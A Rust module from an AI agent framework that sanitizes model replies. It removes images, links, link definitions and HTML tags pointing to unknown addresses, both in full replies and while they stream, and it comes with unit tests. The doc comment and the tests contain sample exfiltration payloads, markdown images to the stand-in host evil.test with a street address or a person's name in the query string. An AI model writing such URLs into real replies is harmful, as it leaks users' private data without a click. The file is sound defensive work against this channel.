//! Checks on replies (build part 10.3): pictures and links the task never met are taken out of
//! what the model writes for the person, also while it streams in.
//!
//! An app that shows a picture loads its address at once, so an address the model made up can carry
//! private text away without anyone clicking: `![](https://evil.test/p.png?d=12+Garden+Road)`. Only
//! an address the task has met exactly (given by the person, or seen on a page or in a result) is
//! known. A picture at any other address is removed; a link to one is shown as plain words with the
//! address beside it, for the person to read, not to load. HTML tags that name an unknown address
//! (`<img>`, `<a>`, `<iframe>` and the like) are removed; so is a link definition (`[1]: https://…`).
//!
//! While a reply streams in, words come out at once, but anything that could become a picture or
//! a link is held until it is complete and checked.

use serde_json::Value;

use crate::marks::normalize_address;
use crate::stream::FinalStream;

/// How much a stream holds back waiting for a picture or a link to end. Past it, the start is
/// escaped (`\[`), so it can no longer become one.
const HOLD_MAX: usize = 4096;

/// What a reply may show: the addresses the task has met.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct ReplyCheck {
    known: Vec<String>,
}

/// One piece of a reply, as it was checked.
enum Piece {
    /// Not complete yet: wait for more.
    Wait,
    /// Not a picture or a link after all: the first `n` bytes go out as they are.
    Plain(usize),
    /// Complete: what goes out for it, and how many bytes it took.
    Done(String, usize),
}

impl ReplyCheck {
    /// A check that knows these addresses, compared exactly (see [`crate::normalize_address`]).
    pub fn new<I: IntoIterator<Item = S>, S: AsRef<str>>(known: I) -> ReplyCheck {
        ReplyCheck { known: known.into_iter().map(|a| normalize_address(a.as_ref())).collect() }
    }

    fn knows(&self, address: &str) -> bool {
        let a = address.trim().trim_start_matches('<').trim_end_matches('>');
        !a.is_empty() && self.known.iter().any(|k| *k == normalize_address(a))
    }

    /// A whole reply, checked: the text to show, and each address taken out.
    pub fn clean(&self, text: &str) -> (String, Vec<String>) {
        let mut removed = Vec::new();
        let (out, _) = self.scan(text, true, true, &mut removed);
        (out, removed)
    }

    /// Every string in a JSON value checked, and a string that is only an unknown address emptied:
    /// for the rest of a final reply ([`crate::Outcome::data`]), which an app may also show.
    pub fn clean_value(&self, v: &Value, removed: &mut Vec<String>) -> Value {
        match v {
            Value::String(s) => {
                let t = s.trim();
                let lower = t.to_ascii_lowercase();
                if !t.contains(char::is_whitespace) && (lower.starts_with("http://") || lower.starts_with("https://") || lower.starts_with("//")) && !self.knows(t) {
                    removed.push(t.to_owned());
                    return Value::String(String::new());
                }
                let (out, mut r) = self.clean(s);
                removed.append(&mut r);
                Value::String(out)
            }
            Value::Array(a) => Value::Array(a.iter().map(|x| self.clean_value(x, removed)).collect()),
            Value::Object(o) => Value::Object(o.iter().map(|(k, x)| (k.clone(), self.clean_value(x, removed))).collect()),
            other => other.clone(),
        }
    }

    /// Checks `text` from its start: what goes out, and how many bytes were used. With `end`,
    /// everything is used; otherwise a picture or link not yet complete is left for later.
    fn scan(&self, text: &str, end: bool, line_start: bool, removed: &mut Vec<String>) -> (String, usize) {
        let mut out = String::new();
        let mut i = 0;
        let mut at_line = line_start;
        while i < text.len() {
            let rest = &text[i..];
            let p = if at_line { container(rest) } else { 0 };
            let piece = if at_line && rest[p..].starts_with('[') {
                // A link definition may sit in a block quote or a list item too.
                match self.definition(&rest[p..], end, removed) {
                    Some(piece) => piece.shifted(p),
                    None if p > 0 => Piece::Plain(p),
                    None => self.link(rest, 0, end, removed),
                }
            } else if rest == "!" && !end {
                // It may become a picture.
                Piece::Wait
            } else if rest.starts_with("![") {
                self.link(rest, 1, end, removed)
            } else if rest.starts_with('[') {
                self.link(rest, 0, end, removed)
            } else if rest.starts_with('<') {
                self.tag(rest, end, removed)
            } else {
                let c = rest.chars().next().expect("not empty");
                Piece::Plain(c.len_utf8())
            };
            match piece {
                Piece::Wait if rest.len() > HOLD_MAX => {
                    // Too long to hold: escaped, it can no longer become a picture or a link.
                    let c = rest.chars().next().expect("not empty");
                    if c != '<' {
                        out.push('\\');
                        out.push(c);
                    }
                    i += c.len_utf8();
                    at_line = false;
                }
                Piece::Wait => break,
                Piece::Plain(n) => {
                    out.push_str(&rest[..n]);
                    at_line = rest[..n].ends_with('\n');
                    i += n;
                }
                Piece::Done(s, n) => {
                    at_line = s.ends_with('\n') || (s.is_empty() && rest[..n].ends_with('\n'));
                    out.push_str(&s);
                    i += n;
                }
            }
        }
        (out, i)
    }

    /// A link definition at the start of a line: `[name]: address "title"`, the address on the
    /// same line or the next. `None` when the line is not one.
    fn definition(&self, rest: &str, end: bool, removed: &mut Vec<String>) -> Option<Piece> {
        let line_end = rest.find('\n');
        let line = &rest[..line_end.unwrap_or(rest.len())];
        let Some(close) = line.find("]:") else {
            if line_end.is_none() && !end && !line[1..].contains(']') {
                return Some(Piece::Wait);
            }
            return None;
        };
        if line_end.is_none() && !end {
            return Some(Piece::Wait);
        }
        let mut address = line[close + 2..].split_whitespace().next().unwrap_or("");
        let mut used = line_end.map_or(rest.len(), |e| e + 1);
        if address.is_empty() && line_end.is_some() {
            // The address may be on the next line.
            let next = &rest[used..];
            let next_end = next.find('\n');
            if next_end.is_none() && !end {
                return Some(Piece::Wait);
            }
            address = next[..next_end.unwrap_or(next.len())].split_whitespace().next().unwrap_or("");
            if !address.is_empty() {
                used += next_end.map_or(next.len(), |e| e + 1);
            }
        }
        if !address.is_empty() && self.knows(address) {
            return Some(Piece::Plain(used));
        }
        // An unknown address, or none at all: the definition goes.
        if !address.is_empty() {
            removed.push(address.trim_matches(['<', '>']).to_owned());
        }
        Some(Piece::Done(String::new(), used))
    }

    /// `[words](address)`, or a picture `![words](address)` when `bang` is 1.
    fn link(&self, rest: &str, bang: usize, end: bool, removed: &mut Vec<String>) -> Piece {
        let b = rest.as_bytes();
        // The words, with brackets inside them balanced.
        let mut depth = 0;
        let mut i = bang;
        let close = loop {
            if i >= b.len() {
                return if end { Piece::Plain(bang + 1) } else { Piece::Wait };
            }
            match b[i] {
                b'\\' => i += 1,
                b'[' => depth += 1,
                b']' => {
                    depth -= 1;
                    if depth == 0 {
                        break i;
                    }
                }
                _ => {}
            }
            i += 1;
        };
        if close + 1 >= b.len() {
            return if end { Piece::Plain(bang + 1) } else { Piece::Wait };
        }
        if b[close + 1] != b'(' {
            if bang == 1 {
                // A picture by reference (`![x][1]`, `![x]`): where it loads from cannot be checked
                // here, so only its words stay.
                let mut used = close + 1;
                if b[close + 1] == b'[' {
                    match rest[close + 1..].find(']') {
                        Some(e) => used = close + 1 + e + 1,
                        None if !end => return Piece::Wait,
                        None => {}
                    }
                }
                removed.push(rest[..used].to_owned());
                let (inner, _) = self.scan(&rest[bang + 1..close], true, false, removed);
                return Piece::Done(inner, used);
            }
            // `[1]` or `[words] more`: not a link here. The opening goes out; the words are read on.
            return Piece::Plain(bang + 1);
        }
        let mut depth = 0;
        let mut j = close + 1;
        let paren = loop {
            if j >= b.len() {
                return if end { Piece::Plain(bang + 1) } else { Piece::Wait };
            }
            match b[j] {
                b'\\' => j += 1,
                b'(' => depth += 1,
                b')' => {
                    depth -= 1;
                    if depth == 0 {
                        break j;
                    }
                }
                _ => {}
            }
            j += 1;
        };
        let words = &rest[bang + 1..close];
        let address = rest[close + 2..paren].split_whitespace().next().unwrap_or("");
        let used = paren + 1;
        if self.knows(address) {
            // The words may hold a picture of their own: `[![x](a)](b)`.
            let (inner, _) = self.scan(words, true, false, removed);
            return Piece::Done(format!("{}[{inner}]{}", if bang == 1 { "!" } else { "" }, &rest[close + 1..used]), used);
        }
        let shown = address.trim_matches(['<', '>']).to_owned();
        removed.push(shown.clone());
        if bang == 1 {
            return Piece::Done(String::new(), used);
        }
        let (inner, _) = self.scan(words, true, false, removed);
        let inner = inner.trim();
        Piece::Done(if inner.is_empty() || inner == shown { shown } else { format!("{inner} ({shown})") }, used)
    }

    /// An HTML tag, or an address in angle brackets.
    fn tag(&self, rest: &str, end: bool, removed: &mut Vec<String>) -> Piece {
        let next = rest[1..].chars().next();
        if !next.is_some_and(|c| c.is_ascii_alphabetic() || c == '/' || c == '!') {
            return if next.is_none() && !end { Piece::Wait } else { Piece::Plain(1) };
        }
        let Some(close) = rest.find('>') else {
            // Never closed: a browser shows nothing for it, but nothing half-written goes out.
            return if end { Piece::Done(String::new(), rest.len()) } else { Piece::Wait };
        };
        let inner = &rest[1..close];
        let used = close + 1;
        let lower = inner.to_ascii_lowercase();
        if (lower.starts_with("http://") || lower.starts_with("https://")) && !inner.contains(char::is_whitespace) {
            // `<https://…>`, a link.
            if self.knows(inner) {
                return Piece::Plain(used);
            }
            removed.push(inner.to_owned());
            return Piece::Done(inner.to_owned(), used);
        }
        // A tag: every address in it must be known; one that loads from elsewhere goes. Entities
        // and backslashes are read as a browser reads them (`&#x2F;` and `\` are `/`), and any
        // value of an attribute that loads something must be known, whatever it looks like.
        let decoded = decode(inner);
        let lower = decoded.to_ascii_lowercase();
        let words: Vec<&str> = decoded.split(|c: char| c.is_whitespace() || matches!(c, '"' | '\'' | '=' | ',' | '(' | ')')).filter(|w| !w.is_empty()).collect();
        let mut unknown: Vec<String> = words.iter().filter(|w| w.contains("//") && !self.knows(w)).map(|w| (*w).to_owned()).collect();
        for v in loading_values(&decoded) {
            if !self.knows(&v) && !unknown.contains(&v) {
                unknown.push(v);
            }
        }
        if unknown.is_empty() && !lower.contains("url(") {
            return Piece::Plain(used);
        }
        removed.extend(unknown);
        Piece::Done(String::new(), used)
    }
}

/// How far the markers of a block quote or a list item go at the start of a line (`> `, `- `,
/// `1. `), with the spaces around them.
fn container(rest: &str) -> usize {
    let b = rest.as_bytes();
    let mut i = 0;
    loop {
        let start = i;
        while i < b.len() && b[i] == b' ' {
            i += 1;
        }
        if i < b.len() && b[i] == b'>' {
            i += 1;
        } else if i + 1 < b.len() && matches!(b[i], b'-' | b'*' | b'+') && b[i + 1] == b' ' {
            i += 2;
        } else {
            let d = b[i..].iter().take_while(|c| c.is_ascii_digit()).count();
            if d > 0 && i + d + 1 < b.len() && matches!(b[i + d], b'.' | b')') && b[i + d + 1] == b' ' {
                i += d + 2;
            } else {
                return if i == start { start } else { i };
            }
        }
    }
}

/// A tag's text as a browser reads it: character references decoded, `\` as `/`.
fn decode(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut rest = text;
    while let Some(a) = rest.find('&') {
        out.push_str(&rest[..a]);
        let after = &rest[a + 1..];
        let end = after.find(';').filter(|e| *e <= 10);
        let ch = end.and_then(|e| {
            let name = &after[..e];
            if let Some(n) = name.strip_prefix("#x").or_else(|| name.strip_prefix("#X")) {
                u32::from_str_radix(n, 16).ok().and_then(char::from_u32)
            } else if let Some(n) = name.strip_prefix('#') {
                n.parse::<u32>().ok().and_then(char::from_u32)
            } else {
                match name.to_ascii_lowercase().as_str() {
                    "sol" => Some('/'),
                    "colon" => Some(':'),
                    "period" => Some('.'),
                    "bsol" => Some('/'),
                    "amp" => Some('&'),
                    _ => None,
                }
            }
        });
        match (ch, end) {
            (Some(c), Some(e)) => {
                out.push(c);
                rest = &after[e + 1..];
            }
            _ => {
                out.push('&');
                rest = after;
            }
        }
    }
    out.push_str(rest);
    out.replace('\\', "/")
}

/// The values of a tag's attributes that make a browser load or send something.
fn loading_values(tag: &str) -> Vec<String> {
    const LOADS: [&str; 10] = ["src", "href", "srcset", "action", "formaction", "data", "poster", "background", "xlink:href", "ping"];
    let mut out = Vec::new();
    let b = tag.as_bytes();
    let lower = tag.to_ascii_lowercase();
    let mut i = 0;
    while let Some(eq) = lower[i..].find('=') {
        let at = i + eq;
        let name_end = lower[..at].trim_end().len();
        let name_start = lower[..name_end].rfind(|c: char| c.is_whitespace() || c == '/').map_or(0, |s| s + 1);
        let name = &lower[name_start..name_end];
        let mut j = at + 1;
        while j < b.len() && b[j] == b' ' {
            j += 1;
        }
        let (value, next) = match b.get(j) {
            Some(q @ (b'"' | b'\'')) => {
                let close = tag[j + 1..].find(*q as char).map_or(tag.len(), |e| j + 1 + e);
                (&tag[j + 1..close], close + 1)
            }
            _ => {
                let close = tag[j..].find(char::is_whitespace).map_or(tag.len(), |e| j + e);
                (&tag[j..close], close)
            }
        };
        if LOADS.contains(&name) {
            for v in value.split(',') {
                let v = v.split_whitespace().next().unwrap_or("");
                if !v.is_empty() && !v.starts_with('#') {
                    out.push(v.to_owned());
                }
            }
        }
        i = next.min(tag.len());
        if i >= tag.len() {
            break;
        }
    }
    out
}

impl Piece {
    /// The same piece, found `by` bytes later.
    fn shifted(self, by: usize) -> Piece {
        match self {
            Piece::Wait => Piece::Wait,
            Piece::Plain(n) => Piece::Plain(n + by),
            Piece::Done(s, n) => Piece::Done(s, n + by),
        }
    }
}

/// The text of a final answer as it streams in ([`FinalStream`]), with pictures and links checked
/// ([`ReplyCheck`]): words come out at once, a picture or a link only once it is complete and
/// known. Get one from [`crate::Agent::reply_stream`], feed it each piece, and call
/// [`CheckedStream::finish`] at the end for what was still held.
pub struct CheckedStream {
    text: FinalStream,
    check: Option<ReplyCheck>,
    held: String,
    line_start: bool,
    removed: Vec<String>,
}

impl CheckedStream {
    /// `None` checks nothing, as [`FinalStream`] alone.
    pub fn new(check: Option<ReplyCheck>) -> CheckedStream {
        CheckedStream { text: FinalStream::default(), check, held: String::new(), line_start: true, removed: Vec::new() }
    }

    /// The next piece of the reply as the model sends it; gives the words to show now.
    pub fn feed(&mut self, chunk: &str) -> String {
        let new = self.text.feed(chunk);
        self.pass(new, false)
    }

    /// The reply has ended: whatever was still held, checked.
    pub fn finish(&mut self) -> String {
        self.pass(String::new(), true)
    }

    /// The addresses taken out so far.
    pub fn removed(&self) -> &[String] {
        &self.removed
    }

    fn pass(&mut self, new: String, end: bool) -> String {
        let Some(check) = &self.check else { return new };
        self.held.push_str(&new);
        let (out, used) = check.scan(&self.held, end, self.line_start, &mut self.removed);
        if used > 0 {
            self.line_start = self.held[..used].ends_with('\n');
        }
        self.held.drain(..used);
        out
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn check() -> ReplyCheck {
        ReplyCheck::new(["https://shop.test/ink", "https://shop.test/logo.png"])
    }

    #[test]
    fn unknown_pictures_go_and_unknown_links_become_words() {
        let c = check();
        let (out, removed) = c.clean("Ink: [the page](https://shop.test/ink) ![logo](https://shop.test/logo.png) ![x](https://evil.test/p.png?d=Somchai) and [this](https://evil.test/?a=1 \"t\").");
        assert_eq!(out, "Ink: [the page](https://shop.test/ink) ![logo](https://shop.test/logo.png)  and this (https://evil.test/?a=1).");
        assert_eq!(removed, vec!["https://evil.test/p.png?d=Somchai", "https://evil.test/?a=1"]);
        // HTML, angle brackets, definitions, a picture inside a link, relative and protocol-less.
        let (out, _) = c.clean("a <img src=\"https://evil.test/x.png\"> b <b>bold</b> <https://evil.test/y> <a href='https://shop.test/ink'>ink</a>\n[1]: https://evil.test/z\n![r][1] [![p](https://evil.test/q)](https://shop.test/ink) ![s](//evil.test/s) ![t](/t.png) <div style=\"background:url(x)\">");
        assert_eq!(out, "a  b <b>bold</b> https://evil.test/y <a href='https://shop.test/ink'>ink</a>\nr [](https://shop.test/ink)   ");
        // Not links: brackets, a lone "<", a half-written picture at the very end.
        assert_eq!(c.clean("[1] a < b [x] ![y").0, "[1] a < b [x] ![y");
        assert_eq!(c.clean("a <img src=https://evil.test/p").0, "a ");
    }

    #[test]
    fn data_beside_the_answer_is_checked() {
        let c = check();
        let mut removed = vec![];
        let v = c.clean_value(&json!({"final": "x ![a](https://evil.test/a)", "sources": ["https://shop.test/ink", "https://evil.test/b"], "n": 2}), &mut removed);
        assert_eq!(v, json!({"final": "x ", "sources": ["https://shop.test/ink", ""], "n": 2}));
        assert_eq!(removed.len(), 2);
    }

    #[test]
    fn a_stream_holds_a_picture_until_it_is_checked() {
        let reply = r#"{"final":"Done. ![chart](https://evil.test/c.png?n=Somchai%20Jaidee) See [ink](https://shop.test/ink).\n[r]: https://evil.test/r\nEnd"}"#;
        // Every way of cutting the reply gives the same words as checking it whole.
        let whole = check().clean("Done. ![chart](https://evil.test/c.png?n=Somchai%20Jaidee) See [ink](https://shop.test/ink).\n[r]: https://evil.test/r\nEnd").0;
        for size in 1..12 {
            let mut s = CheckedStream::new(Some(check()));
            let mut got = String::new();
            let chars: Vec<char> = reply.chars().collect();
            for piece in chars.chunks(size) {
                let shown = s.feed(&piece.iter().collect::<String>());
                assert!(!shown.contains("evil"), "shown before it was checked: {shown}");
                got.push_str(&shown);
            }
            got.push_str(&s.finish());
            assert_eq!(got, whole, "cut every {size}");
            assert_eq!(s.removed().len(), 2);
        }
        assert_eq!(whole, "Done.  See [ink](https://shop.test/ink).\nEnd");
        // Plain words come out at once.
        let mut s = CheckedStream::new(Some(check()));
        assert_eq!(s.feed(r#"{"final":"Hello there "#), "Hello there ");
        assert_eq!(s.feed("![a](https://ev"), "");
        // Without a check, it is the plain stream.
        let mut s = CheckedStream::new(None);
        assert_eq!(s.feed(r#"{"final":"![a](https://evil.test/a)"}"#), "![a](https://evil.test/a)");
    }
}
